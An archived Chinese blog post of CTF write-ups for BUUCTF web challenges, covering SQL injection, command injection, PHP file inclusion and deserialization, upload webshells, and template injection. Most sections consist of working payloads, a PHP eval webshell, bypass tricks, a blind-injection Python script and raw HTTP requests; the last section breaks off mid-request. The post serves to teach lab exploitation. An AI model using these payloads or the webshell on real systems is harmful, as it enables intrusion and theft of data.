---
title: Re:从零开始的BUU的web生活
author: 0raN9e
blog_name: 0raN9e's Blog
blog_url: https://blog.0ran9e.cn/
source_url: https://blog.0ran9e.cn/posts/ctf/buuctf-web
published_at: '2025-03-01'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- web
summary: '[极客大挑战 2019]EasySQL admin'' or 1=1# [极客大挑战 2019]Havefun f12看源码 <!-- $cat=$_GET[''cat'']; echo $cat; if($cat==''dog''){
  echo ''Syc{cat_cat_cat_cat}''; } --> /?cat=dog [...'
license: 版权归原作者所有
content_hash: sha256:b5b12e31736fca876f8031729c1761602c0ab869eb5d85e76c67c00d1ebe88e3
---

> **原文标题**：Re:从零开始的BUU的web生活
> **作者 / 博客**：0raN9e（[0raN9e's Blog](https://blog.0ran9e.cn/)）
> **原文链接**：<https://blog.0ran9e.cn/posts/ctf/buuctf-web>
> **发布日期**：2025-03-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## [极客大挑战 2019]EasySQL

```bash
admin' or 1=1#
```

## [极客大挑战 2019]Havefun

f12看源码

```html
                <!--
        $cat=$_GET['cat'];
        echo $cat;
        if($cat=='dog'){
            echo 'Syc{cat_cat_cat_cat}';
        }
        -->
```

```bash
/?cat=dog
```

## [HCTF 2018]WarmUp

看源码

```html
    <!--source.php-->
```

```php
<?php
    highlight_file(__FILE__);
    class emmm
    {
        public static function checkFile(&$page)
        {
            $whitelist = ["source"=>"source.php","hint"=>"hint.php"];
            if (! isset($page) || !is_string($page)) {
                echo "you can't see it";
                return false;
            }

            if (in_array($page, $whitelist)) {
                return true;
            }

            $_page = mb_substr(
                $page,
                0,
                mb_strpos($page . '?', '?')
            );
            if (in_array($_page, $whitelist)) {
                return true;
            }

            $_page = urldecode($page);
            $_page = mb_substr(
                $_page,
                0,
                mb_strpos($_page . '?', '?')
            );
            if (in_array($_page, $whitelist)) {
                return true;
            }
            echo "you can't see it";
            return false;
        }
    }

    if (! empty($_REQUEST['file'])
        && is_string($_REQUEST['file'])
        && emmm::checkFile($_REQUEST['file'])
    ) {
        include $_REQUEST['file'];
        exit;
    } else {
        echo "<br><img src=\"https://i.loli.net/2018/11/01/5bdb0d93dc794.jpg\" />";
    }
?>
```

`hint.php`

```php
flag not here, and flag in ffffllllaaaagggg
```

```bash
/source.php?file=source.php?/../../../../ffffllllaaaagggg
```

## [ACTF2020 新生赛]Include

```bash
/?file=php://filter/convert.base64-encode/resource=flag.php
```

## [ACTF2020 新生赛]Exec

```bash
127.0.0.1;ls /
```

```bash
127.0.0.1;cat /flag
```

## [GXYCTF2019]Ping Ping Ping

这里主要考察的是分析黑盒过滤了什么从而正常读

```bash
?ip=127.0.0.1|tac$IFS$9index.php
```

```php+html
/?ip=
?>

}
  print_r($a);
  echo "
";
  $a = shell_exec("ping -c 4 ".$ip);
  }
    die("fxck your flag!");
  } else if(preg_match("/.*f.*l.*a.*g.*/", $ip)){
    die("fxck your bash!");
  } else if(preg_match("/bash/", $ip)){
    die("fxck your space!");
  } else if(preg_match("/ /", $ip)){
    die("fxck your symbol!");
    echo preg_match("/\&|\/|\?|\*|\<|[\x{00}-\x{20}]|\>|\'|\"|\\|\(|\)|\[|\]|\{|\}/", $ip, $match);
  if(preg_match("/\&|\/|\?|\*|\<|[\x{00}-\x{1f}]|\>|\'|\"|\\|\(|\)|\[|\]|\{|\}/", $ip, $match)){
  $ip = $_GET['ip'];
if(isset($_GET['ip'])){
```

### 解题1

```bash
?ip=127.0.0.1;a=ag;b=fl;cat$IFS$1$b$a.php
```

### 解题2

利用base64和sh进行读取

```sh
/?ip=1;echo$IFS$1Y2F0IGZsYWcucGhw|base64$IFS$1-d|sh
```

### 解题3

内联执行

```bash
/?ip=1;cat$IFS$1`ls`
```

## [SUCTF 2019]EasySQL

堆叠注入(我已经有些忘了),先进行查库

```sq
query=1;show databases;
```

看的wp这里是

```
select $_POST['query'] || flag from flag
```

### 解题1

```
*,1
```

原理是构成了语句是

```sql
select *,1 || flag from flag
```

实际上是执行

```sql
select *,1 from flag
```

### 解题2

`PIPES_AS_CONCAT` 是 MySQL 的一个 SQL 模式选项。启用后，`||` 会被解释为字符串连接符，而不是逻辑 OR 运算符。

```sql
SET sql_mode = 'PIPES_AS_CONCAT';
```

所以

```sql
1;set sql_mode=PIPES_AS_CONCAT;select 1
```

类似就是

```sql
select set sql_mode=PIPES_AS_CONCAT;select 1,flag from flag
```

## [极客大挑战 2019]LoveSQL

```bash
admin' or 1=1#
1
```

登入得到

```
Your password is '220b8cd38492347b73e6d47a623dcd9a'
```

没啥用继续查

```sql
1' or 1=1 order by 3#
```

测出三列

---

```sql
1'union select 1,2,3#
```

回显是

```
Hello 2！

Your password is '3'
```

---

```sql
1'union select 1,databae(),3#
```

```sql
1'union select 1,group_concat(table_name),3 from information_schema.tables where table_schema="geek"#
```

```sql
1'union select 1,group_concat(column_name),3 from information_schema.columns where table_name="l0ve1ysq1"#
```

```sql
1'union select 1,group_concat(password),3 from l0ve1ysq1#
```

最后查看flag

## [强网杯 2019]随便注

先尝试

```sql
1" or 1=1#
```

输入`select`

```php
return preg_match("/select|update|delete|drop|insert|where|\./i",$inject);
```

大概是堆叠注入吧

```sql
1" or show database()#
```

```sql
1";show database()#
```

```sql
1';show tables#
```

这里我更倾向于先fuzz一下

```json
array(1) {
  [0]=>
  string(16) "1919810931114514"
}

array(1) {
  [0]=>
  string(5) "words"
}
```

```
1';show columns from `words`#
```

```
1';show columns from `1919810931114514`#
```

里面有flag，接下来是三种思路

### 解题1

换表

```sql
1';rename table words to word2;rename table `1919810931114514` to words;ALTER TABLE words ADD id int(10) DEFAULT '12';ALTER TABLE  words CHANGE flag data VARCHAR(100);#
```

```sql
1';show tables#
```

```sql
1';show columns from `words`#
```

```sql
1' or 1=1#
```

利用本来就存在的查询方法帮我们进行查询

### 解题2

利用预处理的方法进行构造，select * from `1919810931114514`进行16进制编码(环境好像有问题没打通，原理是这样的)

```sql
1;SET@a=0x73656c656374202a2066726f6d20603139313938313039333131313435313460;prepare execsql from @a;execute execsql;#
```

### 解题3

利用handler打开查询，也是一个常见的手法

```sql
1';HANDLER `1919810931114514` OPEN;HANDLER `1919810931114514` READ FIRST;HANDLER `1919810931114514` CLOSE;#
```

## [极客大挑战 2019]Secret File

看源码

`/Archive_room.php`

再看

`/action.php`

```html
<!DOCTYPE html>

<html>
<!--
   secr3t.php
-->
</html>
```

```php+html
<html>
    <title>secret</title>
    <meta charset="UTF-8">
<?php
    highlight_file(__FILE__);
    error_reporting(0);
    $file=$_GET['file'];
    if(strstr($file,"../")||stristr($file, "tp")||stristr($file,"input")||stristr($file,"data")){
        echo "Oh no!";
        exit();
    }
    include($file);
//flag放在了flag.php里
?>
</html>
```

```bash
/secr3t.php?file=php://filter/convert.base64-encode/resource=flag.php
```

## [极客大挑战 2019]Http

看源码`/Secret.php`

```
Referer	https://Sycsecret.buuoj.cn
User-Agent	Syclover
X-Forwarded-For	127.0.0.1
```

## [极客大挑战 2019]Upload

```php+html
<script language="php">@eval($_POST[sb])</script>
```

写入图片马，bp抓包拦截改phtml，然后蚁剑连上就行

## [极客大挑战 2019]Knife

```bash
Syc=system('cat /f*');
```

post发包

## [ACTF2020 新生赛]Upload

参考上面的极客大挑战，我直接做法一致

## [极客大挑战 2019]BabySQL

```sql
admin" or 1=1#
```

不能直接登录，bp来fuzz一下吧

主要分为三种，error和nopassword和input

应该是过滤了select和union,还有一些过滤自己测

```sql
1’ununionion seselectlect 1,2,3#
```

```sql
1%27ununionion%20seselectlect%201,2,3%23
```

```sql
 1%27ununionion%20seselectlect%201,database(),3%23
```

```sql
1%27%20ununionion%20seselectlect%201,2,group_concat(table_name)%20frfromom%20infoorrmation_schema.tables%20whwhereere%20table_schema=%27geek%27%23
```

```sql
1%27%20ununionion%20seselectlect%201,2,group_concat(column_name)%20frfromom%20infoorrmation_schema.columns%20whwhereere%20table_schema=%27b4bsql%27%23
```

发现没找到，直接放最后一步吧，慢慢找

```sql
1%27%20ununionion%20seselectlect%201,2,group_concat(flag)%20frfromom%20ctf.Flag%23
```

过程都是一样的，弄清过滤什么就行

## [极客大挑战 2019]PHP

访问`/www.zip`

看class.php

```php
<?php
include 'flag.php';

error_reporting(0);

class Name{
    private $username = 'nonono';
    private $password = 'yesyes';

    public function __construct($username,$password){
        $this->username = $username;
        $this->password = $password;
    }

    function __wakeup(){
        $this->username = 'guest';
    }

    function __destruct(){
        if ($this->password != 100) {
            echo "</br>NO!!!hacker!!!</br>";
            echo "You name is: ";
            echo $this->username;echo "</br>";
            echo "You password is: ";
            echo $this->password;echo "</br>";
            die();
        }
        if ($this->username === 'admin') {
            global $flag;
            echo $flag;
        }else{
            echo "</br>hello my friend~~</br>sorry i can't give you the flag!";
            die();

        }
    }
}
?>
```

```
<?php
class Name{
    private $username = 'nonono';
    private $password = 'yesyes';

    public function __construct($username, $password){
        $this->username = $username;
        $this->password = $password;
    }
}

$obj = new Name('admin', 100);

echo serialize($obj);
?>#修改绕过O:4:"Name":3:{s:14:"%00Name%00username";s:5:"admin";s:14:"%00Name%00password";i:100;}
```

```bash
/index.php?select=O:4:"Name":3:{s:14:"%00Name%00username";s:5:"admin";s:14:"%00Name%00password";i:100;}
```

## [ACTF2020 新生赛]BackupFile

dir找到

```
[15:27:32] 200 -   347B - /index.php.bak
```

下载后

```php
<?php
include_once "flag.php";

if(isset($_GET['key'])) {
    $key = $_GET['key'];
    if(!is_numeric($key)) {
        exit("Just num!");
    }
    $key = intval($key);
    $str = "123ffwsfwefwf24r2f32ir23jrw923rskfjwtsw54w3";
    if($key == $str) {
        echo $flag;
    }
}
else {
    echo "Try to find out source file!";
}
```

```
?key=123
```

## [RoarCTF 2019]Easy Calc

看一下源码

```html
   $('#calc').submit(function(){
        $.ajax({
            url:"calc.php?num="+encodeURIComponent($("#content").val()),
            type:'GET',
            success:function(data){
                $("#result").html(`<div class="alert alert-success">
            <strong>答案:</strong>${data}
            </div>`);
            },
            error:function(){
                alert("这啥?算不来!");
            }
        })
        return false;
    })
```

看一下源码

```php
<?php
error_reporting(0);
if(!isset($_GET['num'])){
    show_source(__FILE__);
}else{
        $str = $_GET['num'];
        $blacklist = [' ', '\t', '\r', '\n','\'', '"', '`', '\[', '\]','\$','\\','\^'];
        foreach ($blacklist as $blackitem) {
                if (preg_match('/' . $blackitem . '/m', $str)) {
                        die("what are you want to do?");
                }
        }
        eval('echo '.$str.';');
}
?>
```

```bash
/calc.php? num=1;var_dump(scandir(chr(47)));
```

读取当前目录的内容找到flag

```bash
/calc.php? num=1;var_dump(include(chr(47).chr(102).chr(49).chr(97).chr(103).chr(103)));
```

考察的偏函数绕过吧

## [极客大挑战 2019]BuyFlag

```php+html
<!--
	~~~post money and password~~~
if (isset($_POST['password'])) {
	$password = $_POST['password'];
	if (is_numeric($password)) {
		echo "password can't be number</br>";
	}elseif ($password == 404) {
		echo "Password Right!</br>";
	}
}
-->
```

```bash
money[]=100000000&password=404abc
cookie:user=1
```

## [BJDCTF2020]Easy MD5

前端一般直接找不到的话抓包看看

```sql
select * from 'admin' where password=md5($pass,true)
```

利用sql特性的md5的字符串`ffifdyop`,进入下一层

```php
<!--
$a = $GET['a'];
$b = $_GET['b'];

if($a != $b && md5($a) == md5($b)){
    // wow, glzjin wants a girl friend.
-->
```

```
?a[]=1&b[]=2
```

```php
<?php
error_reporting(0);
include "flag.php";

highlight_file(__FILE__);

if($_POST['param1']!==$_POST['param2']&&md5($_POST['param1'])===md5($_POST['param2'])){
    echo $flag;
}
```

```bash
param1=psycho%0A%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00W%ADZ%AF%3C%8A%13V%B5%96%18m%A5%EA2%81_%FB%D9%24%22%2F%8F%D4D%A27vX%B8%08%D7m%2C%E0%D4LR%D7%FBo%10t%19%02%82%7D%7B%2B%9Bt%05%FFl%AE%8DE%F4%1F%84%3C%AE%01%0F%9B%12%D4%81%A5J%F9H%0FyE%2A%DC%2B%B1%B4%0F%DEcC%40%DA29%8B%C3%00%7F%8B_h%C6%D3%8Bd8%AF%85%7C%14w%06%C2%3AC%BC%0C%1B%FD%BB%98%CE%16%CE%B7%B6%3A%F3%99%B59%F9%FF%C2&param2=psycho%0A%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00W%ADZ%AF%3C%8A%13V%B5%96%18m%A5%EA2%81_%FB%D9%A4%22%2F%8F%D4D%A27vX%B8%08%D7m%2C%E0%D4LR%D7%FBo%10t%19%02%02%7E%7B%2B%9Bt%05%FFl%AE%8DE%F4%1F%04%3C%AE%01%0F%9B%12%D4%81%A5J%F9H%0FyE%2A%DC%2B%B1%B4%0F%DEc%C3%40%DA29%8B%C3%00%7F%8B_h%C6%D3%8Bd8%AF%85%7C%14w%06%C2%3AC%3C%0C%1B%FD%BB%98%CE%16%CE%B7%B6%3A%F3%9959%F9%FF%C2
```

## [HCTF 2018]admin

### 解题1

弱密码

```
admin :123
```

### 解题2

先随便注册一个账户，然后change password，看源码可以找到

```html
        <!-- https://github.com/woadsl1234/hctf_flask/ -->
```

现在已经没了，源码丢失不方便写，应该就是正常的cookie污染

### 解题3

unicode进行解题

unicode伪造admin进行登入改密码然后再进入进行伪造

## [MRCTF2020]你传你🐎呢

利用`.htaccess`伪造图片马传入，蚁剑连

## [护网杯 2018]easy_tornado

`hints.txt`内容

```
md5(cookie_secret+md5(filename))
```

```
md5(cookie_secret+md5(fllllllllllllag))
```

如题是模板注入

```bash
/error?msg={{handler.settings}}
```

得到

```
{'autoreload': True, 'compiled_template_cache': False, 'cookie_secret': '11e71ec2-6ea2-47d0-b195-23bca3c02b8f'}
```

```python
import hashlib

inner_string = "/fllllllllllllag"
cookie_secret = "11e71ec2-6ea2-47d0-b195-23bca3c02b8f"
inner_md5 = hashlib.md5(inner_string.encode()).hexdigest()
concatenated_string = cookie_secret + inner_md5
outer_md5 = hashlib.md5(concatenated_string.encode()).hexdigest()
print(outer_md5)
```

```bash
/file?filename=/fllllllllllllag&filehash=bd9d4433dc3382c948d7dbc0a2a4ee79
```

这里的疑点是为什么用msg这个注入点，网上好像没有解析。

## [ZJCTF 2019]NiZhuanSiWei

```php
<?php
$text = $_GET["text"];
$file = $_GET["file"];
$password = $_GET["password"];
if(isset($text)&&(file_get_contents($text,'r')==="welcome to the zjctf")){
    echo "<br><h1>".file_get_contents($text,'r')."</h1></br>";
    if(preg_match("/flag/",$file)){
        echo "Not now!";
        exit();
    }else{
        include($file);  //useless.php
        $password = unserialize($password);
        echo $password;
    }
}
else{
    highlight_file(__FILE__);
}
?>
```

```
?text=data://text/plain,welcome to the zjctf&file=php://filter/read=convert.base64-encode/resource=useless.php
```

```php
<?php

class Flag{  //flag.php
    public $file;
    public function __tostring(){
        if(isset($this->file)){
            echo file_get_contents($this->file);
            echo "<br>";
        return ("U R SO CLOSE !///COME ON PLZ");
        }
    }
}
?>
```

```php
<?php

class Flag{  //flag.php
    public $file;
    public function __tostring(){
        if(isset($this->file)){
            echo file_get_contents($this->file);
            echo "<br>";
            return ("U R SO CLOSE !///COME ON PLZ");
        }
    }
}
$exp=new Flag();
$exp->file='flag.php';
echo serialize($exp);
```

```bash
?text=data://text/plain,welcome to the zjctf&file=useless.php&password=O:4:"Flag":1:{s:4:"file";s:8:"flag.php";};
```

## [MRCTF2020]Ez_bypass

```php
I put something in F12 for you
include 'flag.php';
$flag='MRCTF{xxxxxxxxxxxxxxxxxxxxxxxxx}';
if(isset($_GET['gg'])&&isset($_GET['id'])) {
    $id=$_GET['id'];
    $gg=$_GET['gg'];
    if (md5($id) === md5($gg) && $id !== $gg) {
        echo 'You got the first step';
        if(isset($_POST['passwd'])) {
            $passwd=$_POST['passwd'];
            if (!is_numeric($passwd))
            {
                 if($passwd==1234567)
                 {
                     echo 'Good Job!';
                     highlight_file('flag.php');
                     die('By Retr_0');
                 }
                 else
                 {
                     echo "can you think twice??";
                 }
            }
            else{
                echo 'You can not get it !';
            }

        }
        else{
            die('only one way to get the flag');
        }
}
    else {
        echo "You are not a real hacker!";
    }
}
else{
    die('Please input first');
}
}Please input first
```

```bash
POST /?id=psycho%0A%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00W%ADZ%AF%3C%8A%13V%B5%96%18m%A5%EA2%81_%FB%D9%24%22%2F%8F%D4D%A27vX%B8%08%D7m%2C%E0%D4LR%D7%FBo%10t%19%02%82%7D%7B%2B%9Bt%05%FFl%AE%8DE%F4%1F%84%3C%AE%01%0F%9B%12%D4%81%A5J%F9H%0FyE%2A%DC%2B%B1%B4%0F%DEcC%40%DA29%8B%C3%00%7F%8B_h%C6%D3%8Bd8%AF%85%7C%14w%06%C2%3AC%BC%0C%1B%FD%BB%98%CE%16%CE%B7%B6%3A%F3%99%B59%F9%FF%C2&gg=psycho%0A%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00%00W%ADZ%AF%3C%8A%13V%B5%96%18m%A5%EA2%81_%FB%D9%A4%22%2F%8F%D4D%A27vX%B8%08%D7m%2C%E0%D4LR%D7%FBo%10t%19%02%02%7E%7B%2B%9Bt%05%FFl%AE%8DE%F4%1F%04%3C%AE%01%0F%9B%12%D4%81%A5J%F9H%0FyE%2A%DC%2B%B1%B4%0F%DEc%C3%40%DA29%8B%C3%00%7F%8B_h%C6%D3%8Bd8%AF%85%7C%14w%06%C2%3AC%3C%0C%1B%FD%BB%98%CE%16%CE%B7%B6%3A%F3%9959%F9%FF%C2 HTTP/1.1
Host: db1beab5-a17a-48a8-8335-aa8982457f65.node5.buuoj.cn:81
Cache-Control: max-age=0
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6
Upgrade-Insecure-Requests: 1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Referer: http://db1beab5-a17a-48a8-8335-aa8982457f65.node5.buuoj.cn:81/?id=240610708&gg=QNKCDZO
Origin: http://db1beab5-a17a-48a8-8335-aa8982457f65.node5.buuoj.cn:81
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36 Edg/133.0.0.0
Content-Length: 17

passwd=1234567abc
```

## [极客大挑战 2019]HardSQL

利用报错注入

```sql
1'or(updatexml(1,concat(0x7e,database(),0x7e),1))#
```

```sql
1'or(updatexml(1,concat(0x7e,(select(table_name)from(information_schema.tables)where(table_schema)like('geek')),0x7e),1))#
```

```sql
1'or(updatexml(1,concat(0x7e,(select(group_concat(column_name))from(information_schema.columns)where(table_name)like('H4rDsq1')),0x7e),1))#
```

```sql
1'or(updatexml(1,concat(0x7e,(select(group_concat(id,'~',username,'~',password))from(H4rDsq1)),0x7e),1))#
```

拿到一半的flag

```sql
1'or(updatexml(1,concat(0x7e,(select(right(password,35))from(H4rDsq1)),0x7e),1))#
```

## [网鼎杯 2020 青龙组]AreUSerialz

```php
<?php

include("flag.php");

highlight_file(__FILE__);

class FileHandler {

    protected $op;
    protected $filename;
    protected $content;

    function __construct() {
        $op = "1";
        $filename = "/tmp/tmpfile";
        $content = "Hello World!";
        $this->process();
    }

    public function process() {
        if($this->op == "1") {
            $this->write();
        } else if($this->op == "2") {
            $res = $this->read();
            $this->output($res);
        } else {
            $this->output("Bad Hacker!");
        }
    }

    private function write() {
        if(isset($this->filename) && isset($this->content)) {
            if(strlen((string)$this->content) > 100) {
                $this->output("Too long!");
                die();
            }
            $res = file_put_contents($this->filename, $this->content);
            if($res) $this->output("Successful!");
            else $this->output("Failed!");
        } else {
            $this->output("Failed!");
        }
    }

    private function read() {
        $res = "";
        if(isset($this->filename)) {
            $res = file_get_contents($this->filename);
        }
        return $res;
    }

    private function output($s) {
        echo "[Result]: <br>";
        echo $s;
    }

    function __destruct() {
        if($this->op === "2")
            $this->op = "1";
        $this->content = "";
        $this->process();
    }

}

function is_valid($s) {
    for($i = 0; $i < strlen($s); $i++)
        if(!(ord($s[$i]) >= 32 && ord($s[$i]) <= 125))
            return false;
    return true;
}

if(isset($_GET{'str'})) {

    $str = (string)$_GET['str'];
    if(is_valid($str)) {
        $obj = unserialize($str);
    }

}
```

只要跟进read函数是怎么执行就行

```php
<?php

class FileHandler {

    public  $op=2;
    public  $filename="php://filter/read=convert.base64-encode/resource=flag.php";
    public  $content;

}

$exp=new FileHandler();
$exp =serialize($exp);
echo $exp;
```

```bash
?str=O:11:"FileHandler":3:{S:5:"\00\2A\00op";i:2;S:11:"\00\2A\00filename";S:8:"flag.php";S:10:"\00\2A\00content";S:0:"";}
```

## [GXYCTF2019]BabyUpload

测了一下png头也过滤了改个jpeg

```htaccess
<FilesMatch "shell.jpg">
SetHandler application/x-httpd-php
</FilesMatch>
```

```
/upload/172f639b4017aae3ca276bdbf023400a/shell.jpg
```

用蚁剑连一下就行

## [SUCTF 2019]CheckIn

`.user.ini`的马上传，注意加gif89，然后蚁剑连就行

## [GXYCTF2019]BabySQli

```sql
<!--MMZFM422K5HDASKDN5TVU3SKOZRFGQRRMMZFM6KJJBSG6WSYJJWESSCWPJNFQSTVLFLTC3CJIQYGOSTZKJ2VSVZRNRFHOPJ5-->
解密
select * from user where username = '$name'
```

```
name=1' union select 1,2,3#&pw=132
```

源码里有

```php
if($arr[1] == "admin"){
			if(md5($password) == $arr[2]){
				echo $flag;
			}
			else{
				die("wrong pass!");
			}
		}
```

```bash
POST /search.php HTTP/1.1
Host: dfed8b6d-8369-49fb-a3fb-c81035158302.node5.buuoj.cn:81
Origin: http://dfed8b6d-8369-49fb-a3fb-c81035158302.node5.buuoj.cn:81
Upgrade-Insecure-Requests: 1
Cache-Control: max-age=0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36 Edg/133.0.0.0
Accept-Encoding: gzip, deflate
Referer: http://dfed8b6d-8369-49fb-a3fb-c81035158302.node5.buuoj.cn:81/
Content-Length: 13

name=1' union select 1,'admin','e10adc3949ba59abbe56e057f20f883e'#&pw=123456
```

## [GYCTF2020]Blacklist

仿的随便注，没细看直接handler看

```sql
1';show tables#
```

```
FlagHere
```

```sql
1';HANDLER `FlagHere` OPEN;HANDLER `FlagHere` READ FIRST;HANDLER `FlagHere` CLOSE;#
```

## [CISCN2019 华北赛区 Day2 Web1]Hack World

测一下有waf,前端测一会bp看一下waf写脚本。

```python
# -*- coding:utf-8 -*-
# Author: 0raN9e
# Challenge: [CISCN 2019 华北赛区 Day2 Web1]Hack World

import requests
import string

def blind_injection(url):
    flag = ''
    printable_chars = string.printable
    for position in range(1, 60):
        for char in printable_chars:
            payload = '(select(ascii(mid(flag,{0},1))={1})from(flag))'.format(position, ord(char))
            post_data = {"id": payload}
            try:
                res = requests.post(url=url, data=post_data)
                if 'Hello' in res.text:
                    flag += char
                    print(f"Flag so far: {flag}")
                    break
            except requests.RequestException as e:
                print(f"Error: {e}")
                continue
    print(f"Final flag: {flag}")

if __name__ == '__main__':
    url = 'http://183220b5-e8ae-4f31-a048-8e409f5ea1b3.node5.buuoj.cn:81/index.php'
    blind_injection(url)
```

脚本还是要练的。

## [RoarCTF 2019]Easy Java

WEB-INF是java的WEB应用的安全目录

```markdown
1.WEB-INF/web.xml
web应用程序配置文件，描述了servlet和其他的应用组件配置及命名规则。
2.WEB-INF/classes
包含了站点所有用的class文件，包括servlet class和非servlet class
3.WEB-INF/lib
存放web应用需要的JAR文件
4.WEB-INF/src
源码目录，按照包名结构放置各个java文件
5.WEB-INF/database.properties
数据库配置文件
6.WEB-INF/tags
存放了自定义标签文件
7.WEB-INF/jsp
jsp 1.2 一下版本的文件存放位置。
8.WEB-INF/jsp2
存放jsp2.0以下版本的文件。
9.META-INF
相当于一个信息包
```

`WEB-INF/web.xml` 是 Java Web 应用程序中的一个重要配置文件，通常用于定义 Servlet、过滤器、监听器、上下文参数等。它位于 `WEB-INF` 目录下，是 Java EE（现 Jakarta EE）应用程序的标准部署描述文件。

我们在点help可以读取文件内容，但是get传参不行， 用post发包

```
POST /Download HTTP/1.1
Host: a349ce3f-344c-4e08-8542-f70cdd3d18bc.node5.buuoj.cn:81
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6
Cookie: JSESSIONID=A74D21610CC84D499908238CC3027647
Upgrade-Insecure-Requests: 1
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7
referer: http://a349ce3f-344c-4e08-8542-f70cdd3d18bc.node5.buuoj.cn:81/Login
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36 Edg/133.0.0.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 24

filename=WEB-INF/web.xml
```

得到

```xml
    <servlet>
        <servlet-name>FlagController</servlet-name>
        <servlet-class>com.wm.ctf.FlagController</servlet-class>
    </servlet>
    <servlet-mapping>
        <servlet-name>FlagController</servlet-name>
        <url-pattern>/Flag</url-pattern>
    </servlet-mapping>
```

尝试读取

```
filename=WEB-INF/classes/com/wm/ctf/FlagController.class
```

```xm
<ZmxhZ3s2ZGQyYmI3Ni00ZTlkLTQxODEtODljMC1hZTFlYTBiN2Y4ZDJ9Cg=
```

解密就行

## [网鼎杯 2018]Fakebook

前端没东西，尝试看一下

```
http://93707d85-3eb1-4fce-b716-6b619443f821.node5.buuoj.cn:81/robots.txt
User-agent: *
Disallow: /user.php.bak
```

```php
<?php

class UserInfo
{
    public $name = "";
    public $age = 0;
    public $blog = "";

    public function __construct($name, $age, $blog)
    {
        $this->name = $name;
        $this->age = (int)$age;
        $this->blog = $blog;
    }

    function get($url)
    {
        $ch = curl_init();

        curl_setopt($ch, CURLOPT_URL, $url);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
        $output = curl_exec($ch);
        $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
        if($httpCode == 404) {
            return 404;
        }
        curl_close($ch);

        return $output;
    }

    public function getBlogContents ()
    {
        return $this->get($this->blog);
    }

    public function isValidBlog ()
    {
        $blog = $this->blog;
        return preg_match("/^(((http(s?))\:\/\/)?)([0-9a-zA-Z\-]+\.)+[a-zA-Z]{2,6}(\:[0-9]+)?(\/\S*)?$/i", $blog);
    }

}
```

```
123 123 12 123.blog可以登录
```

`URL` 请求的 URL 未经过滤或验证，可能导致 SSRF（服务器端请求伪造）漏洞。

```sql
/view.php?no=1'
```

发现有sql注入

```sql
?no=1 and 1=1
?no=1 order by 5
?no=1 order by 4
```

### 解题1

```sql
?no=-1 Union/**/Select 1,2,3,4--+
```

```
?no=-1 Union/**/Select 1,database(),3,4--+
```

```sql
?no=-1 Union/**/Select 1,group_concat(table_name),3,4 from information_schema.tables where table_schema=database()--+
```

```sql
?no=-1 Union/**/Select 1,group_concat(column_name),3,4 from information_schema.columns where table_name='users'--+
```

```sql
?no=-1 Union/**/Select 1,data,3,4 from users--+
```

```sql
?no=-1 union/**/select 1,2,3,'O:8:"UserInfo":3:{s:4:"name";s:3:"123";s:3:"age";i:12;s:4:"blog";s:29:"file:///var/www/html/flag.php";}'
```

得到然后base64解密

### 解题2

可以发现是root用户利用

```sql
?no=-1 union/**/select 1,load_file("/var/www/html/flag.php"),3,4--+
```

有点遗忘了，注入也不太符合常规的注入，引号都不需要

## [BSidesCF 2020]Had a bad day

```bash
http://8c9c7563-317a-447e-a45f-9dbb7bb6613c.node5.buuoj.cn:81/index.php?category=php://filter/convert.base64-encode/resource=index.php
```

去掉php

然后解密

```php
 <?php
				$file = $_GET['category'];

				if(isset($file))
				{
					if( strpos( $file, "woofers" ) !==  false || strpos( $file, "meowers" ) !==  false || strpos( $file, "index")){
						include ($file . '.php');
					}
					else{
						echo "Sorry, we currently only support woofers and meowers.";
					}
				}
				?>
```

```bash
http://8c9c7563-317a-447e-a45f-9dbb7bb6613c.node5.buuoj.cn:81/index.php?category=php://filter/convert.base64-encode/index/resource=flag
```

base64解密

## [网鼎杯 2020 朱雀组]phpweb

抓包看

```
POST /index.php HTTP/1.1
Host: c8d1e70e-ba6e-47e5-8eea-1fb2003db2ff.node5.buuoj.cn:81
Cache-Control: max-age=0
Accept-Language: zh-CN,zh;q=0.9,en;q=0.8,en-GB;q=0.7,en-US;q=0.6
Upgrade-Insecure-Requests: 1
